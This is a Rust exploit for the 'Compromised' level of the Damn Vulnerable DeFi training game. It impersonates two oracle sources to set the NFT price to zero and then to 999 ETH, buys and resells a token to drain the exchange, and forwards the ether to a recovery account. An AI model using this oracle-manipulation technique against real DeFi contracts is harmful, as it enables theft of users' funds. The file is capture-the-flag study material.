//! Damn Vulnerable DeFi — Compromised.
//!
//! Drain the exchange's 999 ETH to the recovery account, holding no NFTs
//! and leaving the oracle median unchanged.

use alloy::{
    network::TransactionBuilder as _, primitives::U256,
    providers::Provider as _,
};
use ctf::ethereum::damn_vulnerable_defi::compromised::*;
use ctf::{Actor, to_ether};

const SOURCE_ONE: alloy::primitives::Address =
    alloy::primitives::address!("188Ea627E3531Db590e6f1D71ED83628d1933088");
const SOURCE_TWO: alloy::primitives::Address =
    alloy::primitives::address!("A417D473c40a4d42BAd35f147c21eEa7973539D8");

pub struct Exploit;

/// Have two of the three oracle sources report `price` for the token.
async fn post(
    roles: &ctf::Roles,
    oracle: alloy::primitives::Address,
    price: U256,
) -> eyre::Result<()> {
    use alloy::sol_types::SolCall as _;
    for source in [SOURCE_ONE, SOURCE_TWO] {
        ctf::ethereum::damn_vulnerable_defi::the_rewarder::send_as(
            roles,
            source,
            oracle,
            TrustfulOracle::postPriceCall {
                symbol: "DVNFT".to_string(),
                newPrice: price,
            }
            .abi_encode(),
            "an oracle price post",
        )
        .await?;
    }
    Ok(())
}

#[async_trait::async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();
        let exchange = Exchange::new(target.address, provider.clone());

        // Two of the three sources decide the median. On the player's own
        // chain they can act: report a zero price, buy a token for nothing,
        // report the old price, and sell it back for the exchange's balance.
        let roles = crate::clanker::roles()?;

        post(&roles, target.oracle, U256::ZERO).await?;
        let receipt = exchange
            .buyOne()
            .value(U256::from(1u8))
            .from(offender.address())
            .send()
            .await?
            .get_receipt()
            .await?;
        use alloy::sol_types::SolEvent as _;
        let token_id = receipt
            .logs()
            .iter()
            .find_map(|log| log.log_decode::<Exchange::TokenBought>().ok())
            .map(|event| event.inner.data.tokenId)
            .ok_or_else(|| {
                eyre::eyre!("the exchange did not report the bought token")
            })?;
        post(&roles, target.oracle, to_ether(999)).await?;
        let nft = DamnValuableNFT::new(
            exchange.token().call().await?,
            provider.clone(),
        );
        nft.approve(target.address, token_id)
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        exchange
            .sellOne(token_id)
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        provider
            .send_transaction(
                alloy::rpc::types::TransactionRequest::default()
                    .from(offender.address())
                    .to(target.recovery)
                    .value(to_ether(999)),
            )
            .await?
            .get_receipt()
            .await?;
        Ok(())
    }
}
